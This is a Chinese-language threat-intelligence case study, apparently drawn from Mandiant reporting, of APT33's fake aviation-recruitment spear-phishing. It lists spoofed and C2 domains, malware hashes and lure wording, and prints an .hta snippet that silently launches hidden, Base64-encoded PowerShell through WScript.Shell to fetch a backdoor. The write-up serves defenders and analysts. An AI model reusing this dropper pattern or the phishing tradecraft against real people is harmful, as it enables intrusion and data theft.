# [APT] APT33冒充波音等航空防务名企发送高薪招聘邮件诱导点击运行职位描述HTA加载后门案

* **攻击类型**：高危权限诱导 / 鱼叉招聘钓鱼与恶意 HTML 应用程序（`.hta`）执行
* **活跃时间与地区**：2013 年起持续活跃（核心航空/能源鱼叉活动集中于 2016 年中至 2017 年初、2017 年 5 月及 2017–2018 年；2023 年转向大规模云端密码喷洒） · 美国、沙特阿拉伯、韩国（军民用航空航天、防务及石油化工企业与控股集团） · 2016 年单波活动通过 WebShell 邮件模块发送**数百封**鱼叉招聘邮件，2023 年（Peach Sandstorm）针对防务、卫星与制药行业**数千家**机构实施密码喷洒；操作时间严格吻合伊朗夏令时（`+0430 UTC`）及伊朗周六至周三工作日规律
* **涉事软件与样本**：
  * **攻击团伙**：`APT33`（别名 `Peach Sandstorm`（原 `Holmium`，微软）、`Elfin` / `Elfin Team`（赛门铁克）、`Refined Kitten`（CrowdStrike）；评估为伊朗政府/伊斯兰革命卫队 IRGC 背景）
  * **仿冒企业与欺骗域名**：仿冒波音（Boeing）、Alsalam Aircraft Company、沙特航空工业与波音合资企业、诺斯罗普·格鲁曼阿拉伯航空（NGAAKSA）、Vinnell Arabia（沙特国民警卫队航空培训合同商）及沙特石化企业
    * 仿冒域名：`boeing.servehttp[.]com`、`alsalam.ddns[.]net`、`ngaaksa.ddns[.]net`、`ngaaksa.sytes[.]net`、`vinnellarabia.myftp[.]org`
  * **投递工具与漏洞利用**：恶意 `.hta`（HTML Application）职位描述文件（调用 `mshta.exe` / `WScript.Shell` / 隐藏窗口 PowerShell）、`ALFA TEaM Shell`（`ALFASHELL` v2，`ALFA.SHELL.V2.0.1.php`）内置 `Fake Mail` 模块；后期及关联入侵亦利用 `CVE-2018-20250`（WinRAR）、`CVE-2017-11774`（Outlook）及 Atlassian Confluence 漏洞与 `Mimikatz`
  * **恶意家族与定制后门**：
    * 定制释放器与后门：`DROPSHOT`（又称 `Stonedrill`，含波斯语资源与反仿真/内存注入/自删除特性）、`TURNEDUP`（支持文件上传下载、反向 Shell、截屏与系统信息收集，PDB 路径含伊朗开发者句柄 `xman_1365_x`）、`SHAPESHIFT`（磁盘/卷/文件擦除器，由部分在野 `DROPSHOT` 释放）
    * 公开可用远控：`NANOCORE`（商业/公开 RAT）、`NETWIRE`（凭证窃密后门）
  * **C2 域名**：
    * `NANOCORE`：`managehelpdesk[.]com`、`microsoftupdated[.]com`、`osupd[.]com`
    * `NETWIRE`：`mywinnetwork.ddns[.]net`
    * `TURNEDUP`：`www.chromup[.]com`、`www.securityupdated[.]com`、`googlmail[.]net`、`microsoftupdated[.]net`、`syn.broadcaster[.]rocks`、`www.googlmail[.]net`
  * **代表性 MD5 样本哈希**（Mandiant 披露完整清单）：
    * `NANOCORE`：`3f5329cf2a829f8840ba6a903f17a1bf`、`10f58774cd52f71cd4438547c39b1aa7`
    * `NETWIRE`：`663c18cfcedd90a3c91a09478f1e91bc`、`6f1d5c57b3b415edc3767b079999dd50`
    * `DROPSHOT`（释放 `TURNEDUP`）：`8e67f4c98754a2373a49eaf53425d79a`
    * `TURNEDUP`（共 32 个样本，代表哈希）：`c57c5529d91cffef3ec8dadf61c5ffb2`、`c02689449a4ce73ec79a52595ab590f6`、`59d0d27360c9534d55596891049eb3ef`、`797bc06d3e0f5891591b68885d99b4e1`、`8e6d5ef3f6912a7c49f8eb6a71e18ee2`、`32a9a9aa9a81be6186937b99e04ad4be`、`a272326cb5f0b73eb9a42c9e629a0fd8`、`a813dd6b81db331f10efaf1173f1da5d`、`de9e3b4124292b4fba0c5284155fa317`、`b3d73364995815d78f6d66101e718837`、`de7a44518d67b13cda535474ffedf36b`、`b5f69841bf4e0e96a99aa811b52d0e90`、`a2af2e6bbb6551ddf09f0a7204b5952e`、`b189b21aafd206625e6c4e4a42c8ba76`、`aa63b16b6bf326dd3b4e82ffad4c1338`、`c55b002ae9db4dbb2992f7ef0fbc86cb`、`c2d472bdb8b98ed83cc8ded68a79c425`、`c6f2f502ad268248d6c0087a2538cad0`、`c66422d3a9ebe5f323d29a7be76bc57a`、`ae47d53fe8ced620e9969cea58e87d9a`、`b12faab84e2140dfa5852411c91a3474`、`c2fbb3ac76b0839e0a744ad8bdddba0e`、`a80c7ce33769ada7b4d56733d02afbe5`、`6a0f07e322d3b7bc88e2468f9e4b861b`、`b681aa600be5e3ca550d4ff4c884dc3d`、`ae870c46f3b8f44e576ffa1528c3ea37`、`bbdd6bb2e8827e64cd1a440e05c0d537`、`0753857710dcf96b950e07df9cdf7911`、`d01781f1246fd1b64e09170bd6600fe1`、`1381148d543c0de493b13ba8ca17c14f`
    * 关联未归因 `DROPSHOT` / `SHAPESHIFT`：`0ccc9ec82f1d44c243329014b82d3125`、`fb21f3cea1aa051ba2a45e75d46b98b8`、`3e8a4d654d5baa99f8913d8e2bd8a184`、`6b41980aa6966dda6c3f68aeeb9ae2e0`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：注册仿冒航空防务域名并定向投递高薪招聘鱼叉邮件

* **行为序列与强迫交互**：
  1. **基础设施伪装**：APT33 批量注册与沙特航空防务合资项目高度相似的动态域名（如 `boeing.servehttp[.]com`、`alsalam.ddns[.]net`、`ngaaksa.ddns[.]net`、`ngaaksa.sytes[.]net`、`vinnellarabia.myftp[.]org`），精准对应波音与 Alsalam Aircraft Company 的沙特旋翼机支持中心项目，以及负责培训沙特国民警卫队的诺格合资企业（NGAAKSA 与 Vinnell Arabia）。
  2. **定向鱼叉群发与操作失误细节**：2016 年，APT33 利用伊朗黑客圈公开的 `ALFA TEaM Shell`（`ALFASHELL` v2）内置 `Fake Mail` 模块，向航空及 HR/招聘相关从业者发送**数百封**招聘主题鱼叉邮件；2017 年 5 月又以沙特阿拉伯石化公司职位空缺为诱饵定向攻击沙特机构与韩国大型企业集团。在 2016 年少数几次群发中，操作员误留了 `ALFA Shell` 邮件模块的默认配置直接发出，发现后在**数分钟内**重新向同一批收件人补发了剔除默认值的正式伪装邮件。
* **真实诱骗原话 / 界面文案**：

> **【`ALFA TEaM Shell` 误留默认值外发邮件原话】**
> * 发件人：`solevisible@gmail[.]com`
> * 邮件主题：`"your site hacked by me"`（你的网站已被我入侵）
> * 邮件正文：`"Hi Dear Admin"` / `"Hi Dear Admin :)"`（你好，亲爱的管理员）
>
> **【原文转述话术】**
> * 正式投递的招聘钓鱼邮件高度逼真，正文专门针对航空从业者与能源石化员工，列明具体工作岗位机会与优厚薪资待遇，附上仿冒企业的招聘官网链接以及完整的平等雇佣声明（Equal Opportunity hiring statement），诱导收件人点击查看或下载岗位详情文件。

![阶段 1 实景（报告原图）：Mandiant 披露的 APT33 目标分布图（美国航空航天、沙特航空与控股企业、韩国油气石化与企业集团）](../../assets/report_screenshots/p1_perm/cloud-google-com-3a31d5bc7a_82061316.png)

![阶段 1 实景（报告原图）：APT33 用于批量发送招聘鱼叉邮件的 ALFA TEaM Shell v2 Fake Mail 模块界面及默认值参数](../../assets/report_screenshots/p1_perm/cloud-google-com-3a31d5bc7a_e0cea801.png)

#### 阶段 2：诱导点击招聘链接下载并授权运行 `.hta` HTML 应用程序

* **行为序列与强迫交互**：
  1. 受害者点击钓鱼邮件内附的职位链接后，下载或直接打开恶意 HTML 应用程序（`.hta`）文件。
  2. 由于 `.hta` 文件在 Windows 上关联宿主进程 `mshta.exe` 拥有与本地可执行脚本同等的系统权限，浏览器与操作系统安全提示框会询问用户是否允许打开或运行该应用程序；受害者因相信其为波音/Alsalam 航空合资企业的正规职位说明而确认放行。
* **真实诱骗原话 / 界面文案**：

> **【恶意 `.hta` 文件窗口标题与加载提示原话（以 Alsalam Aircraft Company 为诱饵）】**
> * `<title>Supply Specialist , Riyadh, Alsalam Aircraft Company</title>`（利雅得，Alsalam 飞机公司供应链专员）
> * `<h1>Please Wait. Loading ... </h1>`（请稍候，正在加载……）

#### 阶段 3：前台渲染合法求职网站岗位信息以麻痹用户，后台静默执行隐藏脚本

* **行为序列与强迫交互**：
  1. `.hta` 文件被 `mshta.exe` 加载运行后，首先在窗口标题显示真实的航空企业招聘职位名称（如利雅得 Alsalam Aircraft Company 供应链专员），并在界面提示 `"Please Wait. Loading ..."`，随后呈现或跳转至主流正规求职网站上与目标岗位相符的真实招聘启事与岗位描述，令受害者误以为刚刚打开的只是一份普通的网页版职位说明书。
  2. 与此同时，`.hta` 文件内嵌的 `<script>` 脚本在用户毫无察觉的情况下实例化 `ActiveXObject("WScript.Shell")`，以隐藏窗口模式（参数 `0` 与 `-window hidden`）调用 `cmd.exe` 启动经过 Base64 编码（`-enc`）的 PowerShell 命令，自动从远端下载 APT33 定制后门。
* **真实诱骗原话 / 界面文案**：

> **【`.hta` 前台诱饵正文转述】**
> * `.hta` 文件内容包含针对目标个人履历的职位描述，并嵌入指向主流正规招聘网站真实职位公告的链接，使其在视觉和交互上与无害的岗位参考文档无异。

![阶段 3 实景（报告原图）：APT33 恶意 .hta 职位描述样本代码节选（前台伪装为 Alsalam 航空供应链专员招聘页并显示加载提示，后台通过 WScript.Shell 静默拉起隐藏窗口 PowerShell）](../../assets/report_screenshots/p1_perm/cloud-google-com-3a31d5bc7a_fa09e784.png)

#### 阶段 4：植入 `TURNEDUP` / `DROPSHOT` 与远控木马实施长期窃密与横向移动

* **行为序列与强迫交互**：
  1. 隐藏执行的 PowerShell 下载并落地定制释放器 `DROPSHOT` 及定制后门 `TURNEDUP`（或部署公开远控工具 `NANOCORE`、`NETWIRE`）。
  2. 入侵内网后，APT33 通过注册表启动项与计划任务建立持久化，利用 `Mimikatz` 倾倒内存凭证，并大量滥用 PowerShell（`T1059.001`）与 WMI（`T1047`）等系统原生管理命令混入正常运维流量进行横向移动与长期情报窃取（窃取航空技术规范、知识产权及石化能源战略数据）。部分在野 `DROPSHOT` 样本还具备释放具有磁盘与卷擦除能力的 `SHAPESHIFT` 破坏性负载的能力。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **恶意 `.hta` 双面加载代码结构（Mandiant Figure 2 还原）**：利用 HTA 原生可同时解析 HTML 展示层与 Windows Script Host ActiveX 控制层的特性，实现前台正常渲染职位标题/加载提示、后台静默执行编码 PowerShell 载荷：
  ```html
  <h1>Please Wait. Loading ... </h1>

  <head>
  <title>Supply Specialist , Riyadh, Alsalam Aircraft Company</title>
  </head>
  ...
  <script>
  a=new ActiveXObject("WScript.Shell");
  a.run('%windir%\\System32\\cmd.exe /c powershell -window hidden -enc <redacted encoded command>', 0);
  </script>
  ```
* **释放器对抗与语言/人员痕迹**：
  * `DROPSHOT`（又称 `Stonedrill`）：内嵌波斯语（Farsi）资源节，采用高级反仿真（anti-emulation）技术、内存注入部署及外部脚本自删除机制；同时存在时间戳篡改（timestomped）现象。
  * `TURNEDUP` PDB 调试路径：多个样本编译路径中残留伊朗开发/操作人员句柄 `"xman_1365_x"`（曾任伊朗软件工程论坛 Barnamenevis 版主，并在 Shabgard、Ashiyane 论坛注册，与伊朗“Nasr Institute”存在开源情报关联）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [APT33 Targets Aerospace & Energy Sectors | Google Cloud Mandiant](https://cloud.google.com/blog/topics/threat-intelligence/apt33-insights-into-iranian-cyber-espionage)
  * [What is APT33 (Peach Sandstorm / Elfin)? - Wiz](https://www.wiz.io/academy/threat-intel/what-is-apt33)
